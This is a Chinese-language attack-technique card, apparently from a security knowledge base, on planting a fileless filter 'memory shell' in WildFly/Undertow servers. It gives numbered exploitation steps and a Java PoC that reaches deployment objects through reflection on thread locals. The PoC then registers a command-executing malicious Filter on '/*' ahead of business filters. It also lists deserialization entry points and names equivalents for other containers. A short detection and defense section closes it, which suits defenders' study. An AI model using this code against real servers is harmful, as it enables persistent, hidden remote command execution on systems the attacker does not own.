---
id: web-java-component-wildfly-undertow-filter-memshell-deploymentinfo-managedfilters
title: WildFly(Undertow) Filter 内存马：DeploymentInfo.addFilter + insertFilterUrlMapping + Deployment.getFilters().addFilter 动态注册 ManagedFilter
type: scenario
domain: web
path: web/java/component
technique: wildfly-undertow-filter-memshell-deploymentinfo-managedfilters
aliases:
- WildFly 内存马
- Undertow Filter 内存马
- DeploymentInfo insertFilterUrlMapping
- ManagedFilters addFilter
- FilterInfo
- wildfly 26.1.3 内存马
tags:
- java
- wildfly
- undertow
- memshell
- filter
- servlet
- reflection
- javax-servlet
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V763
  verified_at: '2026-11-14T15:38:16+08:00'
  notes: 已对照原文与全部28张截图核对：FilterHandler.filters=Map<DispatcherType,List<ManagedFilter>>（图03-05）、setupServletChains 用 deployment.getFilters()/getDeploymentInfo()/getFilterMappings() 组装（图09/10/17）、FilterMappingInfo 四字段与 insertFilterUrlMapping 源码（图11/12/15）、ManagedFilters.addFilter 含 managedFilterMap.put/addLifecycleObjects/servletPathMatches.invalidate（图20）、DeploymentImpl 构造传入 deploymentInfo 并建 ManagedFilters、deploy() 用 originalDeployment.clone()、FilterInfo 构造要求默认构造器（图23/26-28）均属实；卡内四步注册链与原文代码一致。dedup_review 边界成立：既有 undertow-managedfilter-threadlocal-lifecycle-locate 卡只做定位/篡改已有 ManagedFilter，本卡为注册表注入新 Filter，非同一链，二者并列保留；dup-scan 无相关 pair。affected_versions 按 brief 清除（26.1.3 仅为原文环境版本，非受影响区间）。未验证点：未在 WildFly 实境复跑注入，原文亦未给出命令执行效果截图；JDK17+ 需 add-opens 已在卡内注明。
---

## 一句话结论

WildFly 的 Servlet 层由 Undertow 实现，请求链上的 `FilterHandler` 按 `Map<DispatcherType, List<ManagedFilter>>` 取 Filter；这份 Map 由 `ServletPathMatches.setupServletChains()` 用 `deploymentInfo.getFilterMappings()`（`FilterMappingInfo` 列表）和 `deployment.getFilters().getManagedFilter(name)`（`ManagedFilters` 里的 `ManagedFilter`）拼出。取得当前部署的 `DeploymentInfo` 与 `Deployment` 后，反射执行 `new FilterInfo(name, EvilFilter.class)` → `deploymentInfo.addFilter` → `deploymentInfo.insertFilterUrlMapping(0, name, url, REQUEST)` → `deployment.getFilters().addFilter(filterInfo)`，即可不落盘、不改 web.xml 注册一个执行命令的 Filter 内存马。

## 原理

- **Undertow 的 FilterChain 构建**：`io.undertow.servlet.handlers.FilterHandler` 持有 `Map<DispatcherType, List<ManagedFilter>> filters`，处理请求时 `filters = this.filters.get(dispatcher)`，再用 `new FilterHandler.FilterChainImpl(exchange, filters, next, allowNonStandardWrappers)` 生成链。
- **filters Map 的来源**：`ServletPathMatches.setupServletChains()` 里 `ManagedFilters filters = this.deployment.getFilters()`、`DeploymentInfo deploymentInfo = this.deployment.getDeploymentInfo()`，随后遍历 `deploymentInfo.getFilterMappings()` 的每个 `FilterMappingInfo`，`ManagedFilter filter = filters.getManagedFilter(filterMapping.getFilterName())`，按 dispatcher 执行 `addToListMap(noExtension, filterMapping.getDispatcher(), filter)`。
- **两份数据必须同时更新**：映射表读的是 `DeploymentInfo`（`filterUrlMappings`/`filterServletNameMappings`，由 `insertFilterUrlMapping`/`insertFilterServletNameMapping` 添加，元素是 `FilterMappingInfo(filterName, mappingType, mapping, dispatcher)`）；而实际 Filter 实例读的是运行中的 `Deployment.getFilters()`（`ManagedFilters.managedFilterMap`）。只改其中一处，`setupServletChains` 遍历映射时 `getManagedFilter(name)` 返回 null、或映射不存在，链里都不会有恶意 Filter。
- **ManagedFilters.addFilter 的副作用**：`addFilter(FilterInfo)` 会 `new ManagedFilter(filterInfo, deployment.getServletContext())`、写入 `managedFilterMap`、`deployment.addLifecycleObjects(...)` 并调用 `servletPathMatches.invalidate()`——最后一步让 Undertow 重新构建路径链，因此新 Filter 立即生效。
- **FilterInfo 的构造要求**：`new FilterInfo(String name, Class<? extends Filter> filterClass)` 内部用 `filterClass.getDeclaredConstructor()` + `setAccessible(true)` 建 `ConstructorInstanceFactory`，即恶意 Filter 必须有可用无参构造器、且实现 `javax.servlet.Filter`；类本身要能被 Undertow 的类加载器实例化（内存马常用 `ClassLoader.defineClass` 把字节码定义到 TCCL）。
- **部署对象怎么取**：请求线程的 `Thread.threadLocals` → `table` → 某个 `Entry.value` 是 `io.undertow.servlet.handlers.ServletRequestContext`；其 `currentServletContext`（`ServletContextImpl`）上有 `deploymentInfo`（`DeploymentInfo`，`DeploymentImpl` 构造时传入的克隆体）与 `deployment`（`DeploymentImpl`）字段；也可顺 `deployment.getDeploymentInfo()` 取同一对象。
- **为什么无文件**：全部操作的是部署期构建好的对象图与注册表，不写 JSP/class 到磁盘；进程重启即失效，但存活期间每次匹配请求都会经过恶意 Filter 的 `doFilter`。

## 触发条件

- 目标为 WildFly（原文 26.1.3）或其他基于 Undertow 的 Servlet 容器，且 `javax.servlet` Filter 可用。
- 攻击者已能在 JVM 内执行 Java 代码或加载字节码（反序列化、表达式注入、已有 webshell 等），执行点位于处理 HTTP 请求的线程（需要 `ServletRequestContext`）。
- 可反射访问 `ServletContextImpl`/`DeploymentImpl` 的字段（JDK 8 直接可行；JDK 9+ 对 `Thread.threadLocals` 的私有字段访问需 `--add-opens java.base/java.lang=ALL-UNNAMED`）。
- 目标未部署监控 `ManagedFilters`/`DeploymentInfo` 注册表反射写的 RASP。

## 利用步骤

1. **取上下文**：遍历 `Thread.currentThread().threadLocals.table`，找 `value.getClass().getName().contains("ServletRequestContext")` 的 Entry，取出 `currentServletContext`、`originalResponse`。
2. **取部署对象**：从 `ServletContextImpl` 反射读 `deploymentInfo` 与 `deployment` 字段（或 `deployment.getDeploymentInfo()`）。
3. **建 FilterInfo**：`new FilterInfo(filterName, evilFilterClass)`；`filterName` 用不与现有 Filter 冲突的名字，恶意 Filter 带无参构造器并实现 `javax.servlet.Filter`。
4. **注册映射**：`deploymentInfo.addFilter(filterInfo)`；`deploymentInfo.insertFilterUrlMapping(0, filterName, "/*", DispatcherType.REQUEST)`（pos=0 插到最前，先于业务 Filter）。
5. **挂到运行中的部署**：`deployment.getFilters().addFilter(filterInfo)`——这一步触发 `servletPathMatches.invalidate()`，新的 FilterChain 在后续请求生效。
6. **验证**：访问任意路径，恶意 Filter 的 `doFilter` 执行命令；原文用 `response.addHeader("Status","Work")` 作为注入成功的标志。

## PoC

```java
// 精简骨架；getField 为沿继承链查找并 setAccessible 的工具方法
Object thread = Thread.currentThread();
Object threadLocals = getField(thread, "threadLocals");
Object table = getField(threadLocals, "table");
io.undertow.servlet.api.DeploymentInfo deploymentInfo = null;
io.undertow.servlet.api.Deployment deployment = null;
for (int i = 0; i < java.lang.reflect.Array.getLength(table); i++) {
    Object entry = java.lang.reflect.Array.get(table, i);
    if (entry == null) continue;
    Object value = getField(entry, "value");
    if (value != null && value.getClass().getName().contains("ServletRequestContext")) {
        Object servletContext = getField(value, "currentServletContext"); // ServletContextImpl
        deploymentInfo = (io.undertow.servlet.api.DeploymentInfo) getField(servletContext, "deploymentInfo");
        deployment = (io.undertow.servlet.api.Deployment) getField(servletContext, "deployment");
        break;
    }
}

Class<?> evil = Thread.currentThread().getContextClassLoader().loadClass("com.server.HFilter"); // 已 defineClass
io.undertow.servlet.api.FilterInfo fi =
        new io.undertow.servlet.api.FilterInfo("HFilter", (Class<? extends javax.servlet.Filter>) evil);
deploymentInfo.addFilter(fi);
deploymentInfo.insertFilterUrlMapping(0, "HFilter", "/*", javax.servlet.DispatcherType.REQUEST);
deployment.getFilters().addFilter(fi);
```

恶意 Filter 的 `doFilter` 取参数执行命令写回响应，最后 `chain.doFilter(request, response)` 保持正常业务。

## 变体与关联

- **只改映射/只加 ManagedFilter**：两者任一缺失都不生效——`DeploymentInfo` 的映射决定链里出现哪个名字，`ManagedFilters` 决定该名字解析到什么实例；排查注入失败时先分别回读两处。
- **现有 Filter 篡改**：不改注册表，而是在 `deployment.lifecycleObjects` 里找到已有 `ManagedFilter` 并改其 `filter` 字段，手法见 [[web-java-framework-undertow-managedfilter-threadlocal-lifecycle-locate]]。
- **Servlet 型内存马**：同层还有 `DeploymentInfo.addServlet` + `Deployment.getServlets().addServlet` 的对称路线。
- **入口来源**：WildFly/JBoss 历史反序列化（如 JBoss 4446、CVE-2017-12149）拿到代码执行后可接本卡；其他容器对照 Jetty（`_filterPathMappings`）、Tomcat（`StandardContext.addFilterDef/addFilterMapBefore/filterStart`）、WebSphere（`chainCache`/`_filterWrappers`）。
- **边界**：Filter 类必须对容器类加载器可见且有默认构造器；JDK 17+ 强封装下需处理 `Thread` 私有字段；`DispatcherType` 选错（如漏了 REQUEST）会导致目标请求不经过该 Filter。

## 检测与防御

- 检测：运行期枚举 `DeploymentInfo.filterUrlMappings`/`filterServletNameMappings` 与 `ManagedFilters.managedFilterMap`，比对 web.xml/注解声明的 Filter 清单，发现无配置来源的 Filter 即可疑；监控对 `DeploymentInfo.addFilter`/`insertFilterUrlMapping`/`ManagedFilters.addFilter` 的反射调用与 `servletPathMatches.invalidate()` 异常频繁触发。
- 防御：修补反序列化/表达式注入入口，阻止任意字节码加载；RASP 挂钩 `Field.setAccessible` 与上述注册方法；发现内存马后重启进程并轮换凭据（内存马随进程存活）。
